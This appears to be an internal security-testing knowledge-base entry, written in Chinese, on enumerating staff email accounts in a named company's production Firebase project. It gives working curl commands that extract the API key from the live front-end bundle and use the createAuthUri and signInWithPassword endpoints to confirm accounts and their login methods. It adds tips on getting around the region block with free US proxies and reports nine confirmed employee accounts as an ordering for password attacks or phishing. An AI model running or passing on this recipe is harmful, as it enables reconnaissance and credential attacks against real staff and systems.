# Ruby Sweeps 生产 Firebase（rubysweepsmvp-live）邮箱枚举：createAuthUri + signInWithPassword 双 oracle

> 技术总表：kb 1201（signInWithPassword oracle 脚本/判据）、kb 1203（createAuthUri 变体）。
> 同项目另一面：kb 1214（开放自助注册 + App Check 未强制，可无限铸造 idToken）。
> 本条只记录：**该生产项目未开 Email Enumeration Protection，且 createAuthUri 不需要 App Check token**。

## 0. 结论摘要

| 项 | 实测 |
|---|---|
| Firebase 项目 | `rubysweepsmvp-live`，projectId `152057251501`（生产） |
| apiKey | `AIzaSyC1jg1t…AjcpNLA`（生产 bundle 明文内嵌，kb 中脱敏；复用时从 bundle 取完整值） |
| Email Enumeration Protection | **未开启**：`registered` 与 `signinMethods` 真实返回 |
| App Check | 该端点**未强制**：不带 `X-Firebase-AppCheck` 仍 200（`captchaRequired:true` 只是标志位） |
| 前置凭据 | **无**（未认证即可） |
| 成果 | 9 个 `@rubyplaynetwork.com` 真实员工账号 + 各自登录方式；未取得任何账号/后台权限 |
| 定级 | low（纯信息泄露） |

## 1. 前置条件

1. **美国出口**。`play.` / `dashboard.` / `api.rubysweeps.com` 对中国大陆源 IP 返回
   `403` 738B "not available in your region"（XFF / X-Real-IP / Forwarded / CF-Connecting-IP
   等伪造头均无效，属源 IP 判定）；`identitytoolkit.googleapis.com` 通常可直连，实测用
   `http://3.12.102.40:3128` 这类美国免费代理（会失效，换任意可用出口）。
2. **apiKey 从生产前端 bundle 取**：
   ```bash
   curl -s https://dashboard.rubysweeps.com/deploy-config.json   # {"environment":"prod",...}
   curl -s https://dashboard.rubysweeps.com/js/app.<hash>.js \
     | grep -oE 'AIza[0-9A-Za-z_-]{35}' | sort -u
   ```
   同一 bundle 内 hostname 映射 `dashboard.rubysweeps.com → RUBYSWEEPS_PROD → rubysweepsmvp-live`。
3. **确认 apiKey 归属**：
   ```bash
   curl -s "https://identitytoolkit.googleapis.com/v1/projects?key=$K"
   # 200 {"projectId":"152057251501","authorizedDomains":["localhost",
   #   "rubysweepsmvp-live.firebaseapp.com","rubysweepsmvp-live.web.app",
   #   "play.rubysweeps.com","associateportal.rubysweeps.com","cloud.databricks.com"]}
   ```
4. **邮箱域**：`rubyplaynetwork.com`（员工域，可由 deploy-config / 公开员工邮箱确认）。

## 2. 主 oracle：accounts:createAuthUri（一次请求同时拿注册状态 + 登录方式）

```bash
K='AIzaSyC1jg1t…AjcpNLA'
BASE='https://identitytoolkit.googleapis.com/v1'

# 阳性：已注册员工邮箱
curl -s -X POST "$BASE/accounts:createAuthUri?key=$K" \
  -H 'Content-Type: application/json' \
  --data-binary '{"identifier":"<staff>@rubyplaynetwork.com","continueUri":"http://localhost"}'
# 200 {"kind":"identitytoolkit#CreateAuthUriResponse",
#      "allProviders":["password"],"registered":true,"captchaRequired":true,
#      "signinMethods":["password"],"sessionId":"..."}

# 阴性对照：随机不存在邮箱
curl -s -X POST "$BASE/accounts:createAuthUri?key=$K" \
  -H 'Content-Type: application/json' \
  --data-binary '{"identifier":"zz_nonexist_<rand>@example.com","continueUri":"http://localhost"}'
# 200 {"kind":"identitytoolkit#CreateAuthUriResponse","registered":false,"sessionId":"..."}
```

- `registered:true` + `signinMethods:["password"]` → 可做口令尝试（撞库排序用）；
- `signinMethods:["google.com"]` → 无密码账号，转 SSO / 邮箱钓鱼方向；
- `registered:false` → 未注册；
- `captchaRequired:true` 出现在响应里但**不阻断**本请求，不影响判别。

## 3. 二次确认：accounts:signInWithPassword（零副作用）

```bash
# 已注册：错口令 → INVALID_PASSWORD
curl -s -X POST "$BASE/accounts:signInWithPassword?key=$K" \
  -H 'Content-Type: application/json' \
  --data-binary '{"email":"<staff>@rubyplaynetwork.com","password":"Zz_WrongPw_20842!x","returnSecureToken":true}'
# 400 {"error":{"code":400,"message":"INVALID_PASSWORD","domain":"global",...}}

# 未注册 → EMAIL_NOT_FOUND
# body 换成随机邮箱，其余同上
# 400 {"error":{"code":400,"message":"EMAIL_NOT_FOUND",...}}
```

只提交错口令：不建号、不发重置邮件、不触发验证码；比 `signUp` / `sendOobCode` 安全。

## 4. 判据表

| 观察 | 含义 |
|---|---|
| createAuthUri 200 `registered:true` | 邮箱已注册 |
| createAuthUri `signinMethods:["password"]` | 可做口令尝试 |
| createAuthUri `signinMethods:["google.com"]` | 无密码账号 |
| signInWithPassword `INVALID_PASSWORD` | 已注册（口令错） |
| signInWithPassword `EMAIL_NOT_FOUND` | 未注册 |
| `INVALID_LOGIN_CREDENTIALS`（全候选统一） | 项目已开 Email Enumeration Protection，此路不通 |
| `registered` 恒 false | 同上，保护已开 |
| 401 `Firebase App Check token is invalid.` | 该项目该端点强制 App Check，需按 kb 1201 换 token |
| 429 / `TOO_MANY_ATTEMPTS_TRY_LATER` | 风控，降速或停 |
| 400 `OPERATION_NOT_ALLOWED` / `PASSWORD_LOGIN_DISABLED` | 密码 provider 关闭，只用 createAuthUri |

## 5. 本次枚举结果（脱敏）

共 9 个 `@rubyplaynetwork.com` 真实员工账号可判定存在：

- 7 个 `signinMethods:["password"]`（可直接做口令攻击排序）；
- 1 个存在但无 provider（`allProviders` 为空）；
- `admin@` / `test@` 两个已禁用（回显与正常注册用户不同）。

明文邮箱清单不落知识库，原始文件：`data/tasks/36/i20842/prod_enum.json`。

## 6. 失败常见原因

1. **出口不对**：中国大陆直连 Google 偶发超时/TLS 失败，会被误判成"接口已关"；先确认出口。
2. **邮箱域猜错**：先拿 `usernameDomain` 或已确认员工邮箱，别凭空构造。
3. **项目开了枚举保护**：所有错误码统一，换 `createAuthUri` 也拿不到 `registered` 真值 → 放弃。
4. **调太猛**：Auth 风控会返回统一错误，需与"保护已开"区分；间隔 ≥1s、单域少量候选。
5. **早期请求带了 App Check 头**：本项目不需要；但换别的项目时若全 401，先补 token 再判断。

## 7. 边界

仅信息泄露（账号存在性 + 登录方式）。未取得任何账号、idToken 以外的身份、后台或数据权限；
不做口令爆破、不注册、不发信。报告与知识库必须脱敏真实员工邮箱。
